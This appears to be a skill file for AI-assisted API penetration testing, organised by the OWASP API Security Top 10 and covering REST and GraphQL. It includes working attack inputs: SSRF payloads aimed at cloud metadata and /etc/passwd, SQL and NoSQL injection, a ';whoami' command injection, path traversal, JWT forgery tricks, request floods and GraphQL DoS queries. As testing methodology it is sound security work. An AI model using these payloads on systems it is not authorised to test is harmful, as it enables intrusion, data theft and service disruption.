---
name: api-security
description: API security testing following OWASP API Security Top 10. Covers REST, GraphQL, and gRPC APIs with authentication, authorization, and injection testing.
version: "1.0.0"
author: TYGR Security
tags:
  - api
  - rest
  - graphql
  - grpc
  - authentication
task_types:
  - external
  - internal
tools:
  - burp
  - postman
  - nuclei
  - graphql-cop
  - kiterunner
priority: 85
---

# API Security Testing Skill

## Overview
This skill provides methodology for comprehensive API security testing following OWASP API Security Top 10 2023.

## OWASP API Security Top 10 2023

### API1: Broken Object Level Authorization (BOLA)
The most common API vulnerability - accessing objects by ID without proper authorization.

**Testing**
```http
# Test horizontal privilege escalation
GET /api/v1/users/123/orders → GET /api/v1/users/124/orders
GET /api/v1/accounts/acc_123 → GET /api/v1/accounts/acc_456

# Test with different user tokens
Authorization: Bearer <user_a_token>
GET /api/v1/users/user_b_id/data
```

**Detection Patterns**
- Predictable object IDs (numeric, sequential)
- UUIDs without authorization checks
- Nested resource access (/users/{id}/resource)

### API2: Broken Authentication

**Testing Checklist**
- [ ] Brute force protection
- [ ] Credential stuffing protection
- [ ] JWT validation (algorithm, signature, expiry)
- [ ] Token storage (not in URL)
- [ ] Password reset flow
- [ ] Session invalidation on logout

**JWT Testing**
```bash
# Decode JWT
echo "eyJ..." | base64 -d

# Test algorithm confusion
# Change alg: RS256 to HS256 and sign with public key

# Test none algorithm
{"alg": "none", "typ": "JWT"}

# Test expired tokens
# Modify exp claim and re-sign
```

### API3: Broken Object Property Level Authorization

**Testing**
```http
# Test mass assignment
POST /api/v1/users
{
  "name": "test",
  "email": "test@test.com",
  "role": "admin",        # Should be ignored
  "is_verified": true     # Should be ignored
}

# Test excessive data exposure
GET /api/v1/users/123
# Response includes: password_hash, internal_id, etc.
```

### API4: Unrestricted Resource Consumption

**Testing**
- Rate limiting on all endpoints
- Request size limits
- Pagination limits
- GraphQL query complexity
- File upload size limits

```bash
# Test rate limiting
for i in {1..1000}; do
  curl -s https://api.target.com/endpoint &
done

# Test large payload
curl -X POST https://api.target.com/upload \
  -F "file=@large_file.zip"
```

### API5: Broken Function Level Authorization (BFLA)

**Testing**
```http
# Test admin endpoints with regular user token
GET /api/v1/admin/users
POST /api/v1/admin/settings
DELETE /api/v1/users/123

# Test HTTP method bypass
GET /api/v1/users/123 → DELETE /api/v1/users/123
```

### API6: Unrestricted Access to Sensitive Business Flows

**Testing**
- Purchasing without payment
- Bypassing referral requirements
- Abusing free trials
- Manipulating rewards/points

### API7: Server Side Request Forgery (SSRF)

**Testing Endpoints**
- Image/URL fetching
- Webhook configurations
- PDF generation
- File imports

**Payloads**
```
http://127.0.0.1:80
http://localhost:22
http://[::1]:80
http://169.254.169.254/latest/meta-data/
http://metadata.google.internal/
file:///etc/passwd
```

### API8: Security Misconfiguration

**Checklist**
- [ ] CORS policy
- [ ] Security headers
- [ ] TLS configuration
- [ ] Debug mode disabled
- [ ] Default credentials removed
- [ ] Error messages sanitized

```bash
# Check CORS
curl -H "Origin: https://evil.com" -I https://api.target.com

# Check security headers
curl -I https://api.target.com | grep -i "x-frame\|x-xss\|content-security\|strict-transport"
```

### API9: Improper Inventory Management

- Undocumented API endpoints
- Old API versions still accessible
- Debug/test endpoints in production
- Shadow APIs

**Discovery**
```bash
# API endpoint discovery
kiterunner scan https://api.target.com -w routes.kite

# Version enumeration
curl https://api.target.com/v1/users
curl https://api.target.com/v2/users
curl https://api.target.com/v3/users
```

### API10: Unsafe Consumption of APIs

- Third-party API validation
- Webhook verification
- Data from external sources

## GraphQL Security

### Introspection
```graphql
# Full introspection query
{
  __schema {
    types {
      name
      fields {
        name
        args { name type { name } }
      }
    }
  }
}
```

### GraphQL Vulnerabilities

**Injection**
```graphql
# SQL injection via resolver
{
  user(id: "1' OR '1'='1") {
    name
    email
  }
}
```

**DoS via Deep Nesting**
```graphql
{
  user {
    friends {
      friends {
        friends {
          friends { name }
        }
      }
    }
  }
}
```

**Batching Attack**
```graphql
# Multiple operations in single request
[
  { "query": "{ user(id:1) { name } }" },
  { "query": "{ user(id:2) { name } }" },
  # ... thousands more
]
```

### GraphQL Testing Tools
```bash
# GraphQL endpoint discovery
graphql-cop -t https://target.com/graphql

# Introspection and query generation
graphqlmap -u https://target.com/graphql
```

## REST API Testing

### Authentication Testing
```http
# Test without auth
GET /api/v1/protected HTTP/1.1
Host: api.target.com

# Test with invalid token
Authorization: Bearer invalid_token

# Test with expired token
Authorization: Bearer expired_token

# Test with different user's token
Authorization: Bearer other_user_token
```

### Input Validation
```http
# SQL Injection
GET /api/v1/users?id=1' OR '1'='1

# NoSQL Injection
POST /api/v1/login
{"username": {"$gt": ""}, "password": {"$gt": ""}}

# Command Injection
GET /api/v1/process?file=test;whoami

# Path Traversal
GET /api/v1/files?path=../../../etc/passwd
```

### HTTP Parameter Pollution
```http
GET /api/v1/transfer?to=attacker&amount=1000&to=victim
```

## Automation

### Nuclei Templates
```yaml
id: api-bola-test
info:
  name: BOLA Test
  severity: high

requests:
  - method: GET
    path:
      - "{{BaseURL}}/api/v1/users/{{user_id}}"
    headers:
      Authorization: "Bearer {{token}}"
    matchers:
      - type: status
        status:
          - 200
```

### Postman Collection Testing
```javascript
// Test in Postman
pm.test("No sensitive data exposed", function () {
    var jsonData = pm.response.json();
    pm.expect(jsonData).to.not.have.property('password');
    pm.expect(jsonData).to.not.have.property('password_hash');
    pm.expect(jsonData).to.not.have.property('internal_id');
});
```

## Reporting

For each API finding:
- Endpoint affected
- HTTP method
- Request/Response samples
- OWASP API category
- Business impact
- Remediation steps
